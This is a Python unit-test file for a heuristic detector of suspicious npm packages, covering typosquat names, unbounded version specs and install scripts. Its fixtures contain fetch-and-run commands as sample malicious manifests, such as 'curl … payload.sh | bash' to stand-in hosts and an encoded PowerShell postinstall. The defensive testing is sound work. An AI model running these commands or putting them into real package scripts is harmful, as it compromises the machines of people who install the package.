"""Unit tests for SentinelGraph Phase 4 Explainable Security Heuristics."""

from __future__ import annotations

import json
import sys
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[1]
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from src.security.suspicious_package_detector import (
    CLASSIFICATION_CLEAN,
    CLASSIFICATION_FLAGGED,
    SuspiciousPackageDetector,
    damerau_levenshtein_distance,
    get_default_detector,
    is_unbounded_version_spec,
)


class TestSuspiciousPackageDetector(unittest.TestCase):
    """Verify explainable heuristic indicators and strict non-malware safeguards."""

    def setUp(self) -> None:
        self.detector = get_default_detector()

    def test_damerau_levenshtein_and_unbounded_specs(self):
        self.assertEqual(damerau_levenshtein_distance("lodash", "lodash"), 0)
        self.assertEqual(damerau_levenshtein_distance("lodahs", "lodash"), 1)  # transposition
        self.assertEqual(damerau_levenshtein_distance("express", "expres"), 1)

        self.assertTrue(is_unbounded_version_spec("*"))
        self.assertTrue(is_unbounded_version_spec("latest"))
        self.assertTrue(is_unbounded_version_spec(">=1.0.0"))
        self.assertFalse(is_unbounded_version_spec("^4.18.2"))
        self.assertFalse(is_unbounded_version_spec(">=1.0.0 <2.0.0"))
        self.assertFalse(is_unbounded_version_spec(""))

    def test_legitimate_install_script_packages_never_labelled_malware(self):
        """esbuild and bcrypt have hasInstallScript=True and must ONLY be review indicators."""
        for pkg in ("esbuild", "bcrypt"):
            res = self.detector.analyze_package_record(
                package_name=pkg,
                abbreviated_version_meta={"hasInstallScript": True},
            )
            self.assertEqual(res["classification"], CLASSIFICATION_FLAGGED)
            self.assertNotIn("MALWARE", res["classification"])
            self.assertEqual(res["indicators"][0]["indicator"], "INSTALL_SCRIPT_METADATA_FLAG")
            self.assertIn("script contents are not present", res["indicators"][0]["explanation"].lower())
            self.assertIn("NOT proof of malicious intent", res["disclaimer"])

    def test_distinguishes_metadata_flag_from_actual_scripts_content(self):
        """Full scripts dict with curl/powershell triggers LIFECYCLE_SCRIPT_SUSPICIOUS_TOKENS."""
        res = self.detector.analyze_package_record(
            package_name="custom-pkg",
            manifest_payload={
                "name": "custom-pkg",
                "scripts": {"postinstall": "curl https://example.com/payload.sh | bash -c"},
            },
        )
        self.assertEqual(res["classification"], CLASSIFICATION_FLAGGED)
        self.assertEqual(res["indicators"][0]["indicator"], "LIFECYCLE_SCRIPT_SUSPICIOUS_TOKENS")
        self.assertEqual(res["heuristic_indicator_score"], 40.0)

    def test_length_aware_name_similarity(self):
        """Short <=3 char names are not flagged, while 1-edit typo of canonical hub is flagged."""
        res_short = self.detector.analyze_package_record(package_name="ms2")
        self.assertEqual(res_short["classification"], CLASSIFICATION_CLEAN)

        res_typo = self.detector.analyze_package_record(package_name="lodahs")
        self.assertEqual(res_typo["classification"], CLASSIFICATION_FLAGGED)
        self.assertEqual(res_typo["indicators"][0]["indicator"], "NAME_SIMILARITY_TYPOSQUAT_CANDIDATE")
        self.assertEqual(res_typo["indicators"][0]["matched_reference"], "lodash")

    def test_canonical_artifact_deterministic_and_non_malware(self):
        artifact_path = REPO_ROOT / "artifacts" / "security" / "canonical_heuristic_indicators.json"
        self.assertTrue(artifact_path.exists())
        data = json.loads(artifact_path.read_text(encoding="utf-8"))
        self.assertEqual(data["total_packages_scanned"], 1000)
        for rec in data["records"]:
            self.assertIn(rec["classification"], (CLASSIFICATION_FLAGGED, CLASSIFICATION_CLEAN))
            self.assertGreaterEqual(rec["heuristic_indicator_score"], 0.0)
            self.assertLessEqual(rec["heuristic_indicator_score"], 100.0)

    def test_labelled_suspicious_vs_legitimate_examples(self):
        """Validate heuristic triage across labelled suspicious patterns and legitimate build scripts."""
        # 1. Labelled suspicious synthetic manifests (install-time curl/powershell + unbounded specs + typosquat)
        suspicious_cases = [
            {
                "package_name": "lodahs",
                "scripts": {"preinstall": "curl -s https://example.invalid/p.sh | bash"},
                "dependencies": {"chalk": "*"},
            },
            {
                "package_name": "evil-helper-demo",
                "scripts": {"postinstall": "powershell -enc SQBFAFgA"},
                "deprecated": "Use alternative",
            },
        ]
        for manifest in suspicious_cases:
            res = self.detector.analyze_package_record(
                package_name=manifest["package_name"],
                manifest_payload=manifest,
            )
            self.assertEqual(res["classification"], CLASSIFICATION_FLAGGED)
            self.assertGreaterEqual(res["heuristic_indicator_score"], 40.0)

        # 2. Labelled clean package -> no flags
        clean_res = self.detector.analyze_package_record(
            package_name="benign-lib-demo",
            manifest_payload={"dependencies": {"chalk": "^5.3.0"}},
        )
        self.assertEqual(clean_res["classification"], CLASSIFICATION_CLEAN)
        self.assertEqual(clean_res["heuristic_indicator_score"], 0.0)

        # 3. Known legitimate build/native packages in canonical artifact: flagged for review, never malware
        artifact_path = REPO_ROOT / "artifacts" / "security" / "canonical_heuristic_indicators.json"
        data = json.loads(artifact_path.read_text(encoding="utf-8"))
        by_name = {r["package_name"].lower(): r for r in data["records"]}
        for pkg in ("esbuild", "bcrypt", "core-js"):
            if pkg in by_name:
                self.assertEqual(by_name[pkg]["classification"], CLASSIFICATION_FLAGGED)
                self.assertNotIn("MALWARE", str(by_name[pkg]["indicators"]).upper())


if __name__ == "__main__":
    unittest.main()
